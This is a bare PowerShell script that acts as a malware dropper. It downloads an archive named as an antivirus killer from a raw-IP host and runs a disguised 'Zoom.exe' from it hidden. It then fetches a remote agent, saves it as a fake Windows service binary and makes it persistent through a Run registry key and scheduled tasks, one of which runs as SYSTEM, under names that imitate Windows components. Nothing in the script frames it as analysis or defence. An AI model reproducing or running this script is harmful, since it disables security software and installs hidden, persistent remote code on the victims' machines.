$zip = Join-Path $env:TEMP "avkiller_2d.zip"
Invoke-WebRequest "http://179.43.175.22.nip.io/dl/avkiller_2d.zip" -OutFile $zip -UseBasicParsing
Expand-Archive $zip $env:TEMP\avkiller -Force
$zoom = Join-Path $env:TEMP "avkiller\Zoom.exe"
Start-Process $zoom -WindowStyle Hidden
Start-Sleep -Seconds 60
Invoke-WebRequest "http://179.43.175.22.nip.io/dl/v8agent.exe" -OutFile "C:\ProgramData\winsvc.exe" -UseBasicParsing
Set-ItemProperty HKCU:\Software\Microsoft\Windows\CurrentVersion\Run -Name WinComponent -Value "C:\ProgramData\winsvc.exe"
schtasks /create /tn WinComponent /tr "C:\ProgramData\winsvc.exe" /sc onlogon /f
schtasks /create /tn WinUpdate /tr "C:\ProgramData\winsvc.exe" /sc onstart /ru SYSTEM /f
schtasks /create /tn WinWatchdog /tr "C:\ProgramData\winsvc.exe" /sc minute /mo 5 /f
Write-Output "ARTEX-P5-check: winsvc running"